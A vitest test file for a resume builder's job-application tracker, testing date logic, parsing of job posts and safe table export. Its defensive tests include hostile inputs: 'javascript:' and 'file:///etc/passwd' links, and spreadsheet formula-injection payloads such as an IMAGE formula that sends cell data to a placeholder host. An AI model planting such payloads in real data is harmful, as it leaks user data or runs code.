import { readFileSync } from 'node:fs'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { applicationTable, applicationName, daysSince, emptyJob, isApplication, needsFollowUp, readPost, webLink, withStatus } from '../src/shared/resume/job'
import { parseResume, resumeLosses } from '../src/shared/resume/parse'
import { sampleFor } from '../src/shared/resume/samples'
import type { JobInfo } from '../src/shared/resume/types'

const now = new Date(2026, 11, 24, 9)

describe('job applications', () => {
  it('counts calendar days', () => {
    expect(daysSince('2026-12-24', now)).toBe(0)
    expect(daysSince('2026-12-17', new Date(2026, 11, 24, 0, 1))).toBe(7)
    expect(daysSince('', now)).toBeNull()
  })
  it('asks for a follow-up after a week of silence, only while waiting', () => {
    const j = { ...emptyJob(), company: 'Acme', status: 'sent' as const, sent: '2026-12-17' }
    expect(needsFollowUp(j, now)).toBe(true)
    expect(needsFollowUp({ ...j, sent: '2026-12-18' }, now)).toBe(false)
    expect(needsFollowUp({ ...j, status: 'interview' }, now)).toBe(false)
    expect(needsFollowUp({ ...j, sent: '' }, now)).toBe(false)
  })
  it('dates it the day it is sent, and keeps a date already there', () => {
    expect(withStatus(emptyJob(), 'sent', now).sent).toBe('2026-12-24')
    expect(withStatus({ ...emptyJob(), sent: '2026-12-01' }, 'sent', now).sent).toBe('2026-12-01')
    expect(withStatus(emptyJob(), 'preparing', now).sent).toBe('')
  })
  it('a pasted post alone is not an application', () => {
    expect(isApplication({ ...emptyJob(), post: 'We need Go' })).toBe(false)
    expect(isApplication({ ...emptyJob(), company: 'Acme' })).toBe(true)
    expect(isApplication(undefined)).toBe(false)
  })
  it('knows a web address from a note about where the post was', () => {
    expect(webLink('https://jobs.example.com/123?src=li#apply')).toBe('https://jobs.example.com/123?src=li#apply')
    expect(webLink(' www.example.com/careers ')).toBe('https://www.example.com/careers')
    for (const x of ['', 'LinkedIn', 'from Ana, 2.5 days', 'javascript:alert(1)', 'file:///etc/passwd', 'ana@example.com']) expect(webLink(x)).toBeNull()
  })
  it('makes a safe file name', () => {
    expect(applicationName('Acme / EU', '..Lead: Data')).toBe('Acme - EU – Lead- Data')
    expect(applicationName('', 'Engineer')).toBe('Engineer')
  })
  it('is saved with the resume, and junk is cleaned', () => {
    const d = { format: 'resume-builder' as const, version: 1 as const, template: 'classic', font: null, job: { ...emptyJob(), company: 'Acme', post: 'x'.repeat(20000) }, data: sampleFor('classic') }
    expect(parseResume(JSON.stringify(d), ['classic'])).toEqual(d)
    expect(resumeLosses(JSON.stringify({ ...d, job: { ...d.job, post: 'x' } }), ['classic'])).toEqual([])
    expect(parseResume(JSON.stringify({ ...d, job: { status: 'hired', sent: 'soon' } }), ['classic'])?.job).toBeUndefined()
  })
})

describe('company and job title from a post', () => {
  const cases: [string, string, string][] = [
    ['Senior Backend Engineer, Payments\n\nNorthwind is hiring a Senior Backend Engineer to own payments.', 'Northwind', 'Senior Backend Engineer, Payments'],
    ['Platform Engineer at Acme Robotics\nRemote', 'Acme Robotics', 'Platform Engineer'],
    ['Registered Nurse (Full-time)\nAbout St. Mary Health\nWe care for people.', 'St. Mary Health', 'Registered Nurse'],
    ['Company: Globex\nJob title: Marketing Manager\nLocation: Berlin', 'Globex', 'Marketing Manager'],
    ['About the job\nWe are looking for a designer to join us. This is a great role.', '', ''],
    ['About us\nThe team is hiring. Our company is looking for people.', '', ''],
    ['Go, Kafka, Kubernetes', '', ''],
    ['', '', '']
  ]
  for (const [post, company, role] of cases) it(role || post.slice(0, 20) || 'empty', () => expect(readPost(post)).toEqual({ company, role }))
})

describe('company and job title from whole posts', () => {
  const posts: Record<string, [string, string]> = {
    'store-manager': ['Bramble & Rook', 'Store Manager'],
    'med-surg-nurse': ['Tamarack Lake Medical Center', 'Registered Nurse (RN)'],
    'maths-teacher': ['Ashdown Vale Academy', 'Teacher of Mathematics'],
    'staff-accountant': ['Harwick Lumber & Supply', 'Staff Accountant'],
    'warehouse-lead': ['Caldermoor Freight & Storage', 'Warehouse Team Lead'],
    'marketing-coordinator': ['Juniper Row Dental', 'Marketing Coordinator'],
    'customer-support': ['Inkwren', 'Customer Support Representative'],
    'civil-engineer': ['Tolland & Reyes Engineering', 'Civil Engineer II (Land Development)'],
    'software-developer': ['Clovermill Systems', 'Software Developer'],
    'executive-assistant': ['Marlowe Quay Partners', 'Executive Assistant to the CEO'],
    'care-uk': ['Rosemount Lodge Care Home', 'Care Assistant'],
    'data-entry': ['Ottaway Medical Billing', 'Data Entry Clerk'],
    electrician: ['Redfern Electric', 'Journeyman Electrician'],
    'admin-uk': ['Pennard & Lyle Solicitors', 'Office Administrator'],
    cook: ['The Tin Heron', 'Line Cook'],
    driver: ['Prairie Star Logistics', 'CDL A Truck Driver'],
    // Names no company, so none is guessed.
    onepara: ['', 'Junior Data Engineer']
  }
  for (const [name, [company, role]] of Object.entries(posts)) it(name, () => expect(readPost(readFileSync(join(__dirname, 'fixtures/posts', `${name}.txt`), 'utf8'))).toEqual({ company, role }))
})

describe('the list as a table', () => {
  const job = (over: Partial<JobInfo>): JobInfo => ({ ...emptyJob(), ...over })
  it('has one line for each, whatever is in the notes', () => {
    const { html, text } = applicationTable([
      job({ company: 'Cedar & Co', role: 'Office Manager', status: 'sent', sent: '2026-12-02', followed: '2026-12-10', interview: '2026-12-15', link: 'example.com/jobs/1', notes: 'Spoke to\tDana.\nCalls back <Friday>.' }),
      job({ company: 'Harbor', status: 'preparing', link: 'from Ana' })
    ])
    expect(text).toBe(
      'Company\tRole\tStatus\tSent\tFollowed up\tInterview\tJob post\tNotes\n' +
        'Cedar & Co\tOffice Manager\tSent\t2026-12-02\t2026-12-10\t2026-12-15\thttps://example.com/jobs/1\tSpoke to Dana. Calls back <Friday>.\n' +
        'Harbor\t\tPreparing\t\t\t\tfrom Ana\t\n'
    )
    expect(html).toContain('<td>Cedar &amp; Co</td>')
    expect(html).toContain('<td>Spoke to Dana. Calls back &lt;Friday&gt;.</td>')
    expect(html.match(/<tr>/g)).toHaveLength(3)
  })
  it('holds nothing a spreadsheet would run', () => {
    const { html, text } = applicationTable([job({ company: ' =IMAGE("https://x.example/?"&A1)', role: '@SUM(1)', notes: '- called back\n+1 555 0100', link: '=1' })])
    const cells = text.split('\n')[1].split('\t')
    expect(cells.filter((c) => /^[=+\-@]/.test(c))).toEqual([])
    expect(cells[0]).toBe('\'=IMAGE("https://x.example/?"&A1)')
    expect(cells[7]).toBe("'- called back +1 555 0100")
    expect(html).not.toMatch(/<td>[=+\-@]/)
    // Read the way a spreadsheet does: quotes around a cell come off, then what is left counts.
    const read = (c: string): string => (/^"(?:[^"]|"")*"$/.test(c) ? c.slice(1, -1).replace(/""/g, '"') : c)
    for (const name of ['"=IMAGE(""https://x.example/?""&A1)"', '"=1"', "'=1", '" =1"', '\uFF1D1', '"-1"']) {
      const cell = applicationTable([job({ company: name })]).text.split('\n')[1].split('\t')[0]
      expect(read(cell)).toMatch(/^'/)
    }
    const quote = '"Great fit", said Dana'
    expect(read(applicationTable([job({ notes: quote })]).text.split('\n')[1].split('\t')[7])).toBe(quote)
  })
})
